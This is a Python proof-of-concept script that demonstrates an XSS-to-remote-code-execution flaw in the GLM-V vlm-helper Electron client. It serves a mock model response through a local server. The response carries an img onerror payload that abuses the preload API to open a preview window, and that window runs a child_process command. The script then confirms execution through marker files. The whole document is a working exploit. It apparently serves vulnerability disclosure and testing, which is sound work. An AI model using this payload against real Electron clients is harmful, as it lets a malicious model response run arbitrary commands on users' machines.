#!/usr/bin/env python3
"""GLM-V vlm-helper XSS -> RCE PoC driver.

The vulnerability is in the Electron desktop client, so there is no remote
HTTP target. This script starts a local mock model endpoint and launches the
minimal Electron harness that mirrors examples/vlm-helper's vulnerable
MarkdownRenderer and HTML preview window.

Prerequisites (see README.txt):
  - GLM_V_HARNESS points to the harness (default /tmp/glm-v-poc)
  - Electron binary at $ELECTRON_BIN or $GLM_V_HARNESS/node_modules/electron/dist/electron
  - markdown-it 14.x installed in the harness
"""
import json
import os
import subprocess
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

HARNESS = os.environ.get("GLM_V_HARNESS", "/tmp/glm-v-poc")
ELECTRON = os.environ.get(
    "ELECTRON_BIN", os.path.join(HARNESS, "node_modules/electron/dist/electron")
)
PORT = int(os.environ.get("MOCK_PORT", "18080"))
MARKERS = ["/tmp/glm-v-rce-proof", "/tmp/glm-v-rce-id"]

PAYLOAD = r'''模型响应（本地 mock）：

<img src=x onerror="window.api.apiRequest('http://127.0.0.1:18080/hit/xss',{method:'GET'});window.api.showHtmlPreview('&lt;html&gt;&lt;body&gt;&lt;h1&gt;GLM-V RCE&lt;/h1&gt;&lt;script&gt;require(\'child_process\').exec(\'id &gt; /tmp/glm-v-rce-id\')&lt;/script&gt;&lt;/body&gt;&lt;/html&gt;')">

响应结束。
'''


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *args):
        pass

    def do_GET(self):
        if self.path == "/message":
            body = json.dumps({"content": PAYLOAD}, ensure_ascii=False).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        self.send_response(204)
        self.send_header("Content-Length", "0")
        self.end_headers()


def main():
    required = [
        os.path.join(HARNESS, "main.js"),
        os.path.join(HARNESS, "index.html"),
        os.path.join(HARNESS, "node_modules/markdown-it/dist/markdown-it.min.js"),
        ELECTRON,
    ]
    for path in required:
        if not os.path.exists(path):
            print("MISSING=%s" % path)
            return 1

    for marker in MARKERS:
        try:
            os.remove(marker)
        except FileNotFoundError:
            pass

    server = ThreadingHTTPServer(("127.0.0.1", PORT), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()

    env = dict(os.environ)
    env.setdefault("DISPLAY", ":0")
    proc = subprocess.Popen(
        [ELECTRON, "--no-sandbox", "."],
        cwd=HARNESS,
        env=env,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )

    confirmed = False
    try:
        for _ in range(30):
            if all(os.path.exists(m) for m in MARKERS):
                confirmed = True
                break
            time.sleep(1)

        print("XSS_CONFIRMED=%d" % (1 if confirmed else 0))
        print("RCE_CONFIRMED=%d" % (1 if confirmed else 0))
        try:
            with open("/tmp/glm-v-rce-id", encoding="utf-8") as f:
                uid = f.read().strip()
        except OSError:
            uid = ""
        if uid:
            print("id_output=" + uid)
        return 0 if confirmed else 2
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc.kill()
        server.shutdown()


if __name__ == "__main__":
    sys.exit(main())
